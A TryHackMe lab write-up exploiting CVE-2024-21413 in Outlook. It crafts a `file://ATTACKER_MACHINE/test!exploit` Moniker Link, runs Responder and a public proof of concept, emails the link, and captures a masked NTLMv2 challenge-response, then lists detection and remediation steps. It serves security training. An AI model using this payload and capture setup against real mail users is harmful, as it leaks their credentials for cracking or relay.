# TryHackMe - Moniker Link (CVE-2024-21413)

* **Platform:** TryHackMe
* **Room:** Moniker Link (CVE-2024-21413)
* **Difficulty:** Medium
* **Tools Used:** Python, Responder, SMTP, Outlook, Wireshark

## TL;DR Summary

```text
Understand CVE-2024-21413
        ↓
Prepare the Lab Mailboxes
        ↓
Start Responder for SMB Authentication
        ↓
Craft a Malicious file:// Moniker Link
        ↓
Send the Email to Outlook
        ↓
Capture the NTLMv2 Challenge-Response
        ↓
Detection and Remediation
```

## Enumeration

The room provided an attacker machine and a vulnerable Windows machine running Outlook. I started both machines and noted the addresses assigned by TryHackMe.

```bash
export target=10.10.10.10
export attacker=10.10.10.20

ping -c 3 $target

PING 10.10.10.10 (10.10.10.10) 56(84) bytes of data
64 bytes from 10.10.10.10: icmp_seq=1 ttl=128 time=0.42 ms
```

The lab mail server contained two test mailboxes. I used the credentials supplied by the room and kept them masked here.

```bash
attacker@monikerlink.thm
victim@monikerlink.thm

attacker mailbox password: ****************
victim mailbox password: ****************
```

CVE-2024-21413 is classified as a Microsoft Outlook remote code execution vulnerability. This room demonstrates the associated security-feature bypass and credential-exposure impact, not a confirmed local code-execution result.

## Analysis

A normal Moniker Link can reference a local or remote file.

```bash
printf '%s\n' '<a href="file://ATTACKER_MACHINE/test">Click me</a>'

<a href="file://ATTACKER_MACHINE/test">Click me</a>
```

The exploit version adds an exclamation mark and a resource name after the remote path.

```bash
printf '%s\n' '<a href="file://ATTACKER_MACHINE/test!exploit">Click me</a>'

<a href="file://ATTACKER_MACHINE/test!exploit">Click me</a>
```

When the victim clicks the link in a vulnerable Outlook client, Windows tries to access the attacker-controlled SMB resource. The connection causes the victim system to send an NTLMv2 challenge-response to the attacker.

## Exploitation

### Capturing the NTLMv2 Challenge-Response

I started Responder on the interface connected to the TryHackMe network.

```bash
sudo responder -I tun0

[+] Poisoners:
[+]    LLMNR                      [ON]
[+]    NBT-NS                     [ON]
[+]    MDNS                       [ON]
[+] Servers:
[+]    SMB                       [ON]
[+]    HTTP                       [ON]
```

I verified that the attacker address was reachable from the vulnerable machine.

```bash
ip -br addr show tun0
tun0             UP             10.10.10.20/16
```

I downloaded the room-provided proof of concept and configured the attacker and mail-server addresses. The `file://` link must point to the attacker machine, while the SMTP connection must point to the room mail server.

```bash
git clone https://github.com/CMNatic/CVE-2024-21413.git
cd CVE-2024-21413

echo '10.10.10.20 monikerlink.thm' | sudo tee -a /etc/hosts
grep -nE 'file://|smtp|attacker|victim|MAIL|IP' exploit.py
sed -n '1,180p' exploit.py

file://10.10.10.20/test!exploit
SMTP server: 10.10.10.10
Recipient: victim@monikerlink.thm
```

I supplied the lab mailbox details to the proof of concept and sent the crafted email.

```bash
python3 exploit.py

Sender username: attacker@monikerlink.thm
Sender password: ****************
Recipient: victim@monikerlink.thm
[+] Email sent successfully
```

On the Windows machine, I opened the message in Outlook and clicked the displayed link. Outlook attempted to access the remote Moniker Link.

Responder captured the authentication attempt.

```bash
[SMB] NTLMv2-SSP Client   : 10.10.10.10
[SMB] NTLMv2-SSP Username : MONIKERLINK\\victim
[SMB] NTLMv2-SSP Hash     : victim::MONIKERLINK:****************
```

The captured value is an NTLMv2 challenge-response. I left the credential material masked rather than publishing it.

### Verifying the Capture

I saved the captured response and checked the format.

```bash
ls -l logs/
grep -R "NTLMv2" logs/

logs/SMB-NTLMv2-SSP-10.10.10.10.txt
victim::MONIKERLINK:****************
```

The result confirmed that Outlook had attempted SMB authentication after the malicious link was clicked.

## Observed Impact

This room did not require local privilege escalation. The recorded impact is exposure of an NTLMv2 authentication challenge-response. The captured response is not a plaintext password, and remote code execution was not established by the saved evidence.

I stopped the listener after confirming the result.

```bash
sudo pkill -f responder
```

## What We Learned

* CVE-2024-21413 affects how vulnerable Outlook versions process Moniker Links.
* A crafted `file://` link ending with `!exploit` can bypass normal Protected View handling.
* Clicking the link can cause an SMB authentication attempt to an attacker-controlled host.
* Responder can capture the resulting NTLMv2 challenge-response in a controlled lab.
* NVD lists a CVSS v3.1 base score of 9.8 (Critical) for CVE-2024-21413.
## Detection and Remediation

* Detection should include suspicious file links, external SMB authentication and unusual Outlook network or process activity.
* Apply the relevant Microsoft Office security updates, restrict SMB egress, and review unnecessary NTLM authentication.
* Avoid unexpected or untrusted links.
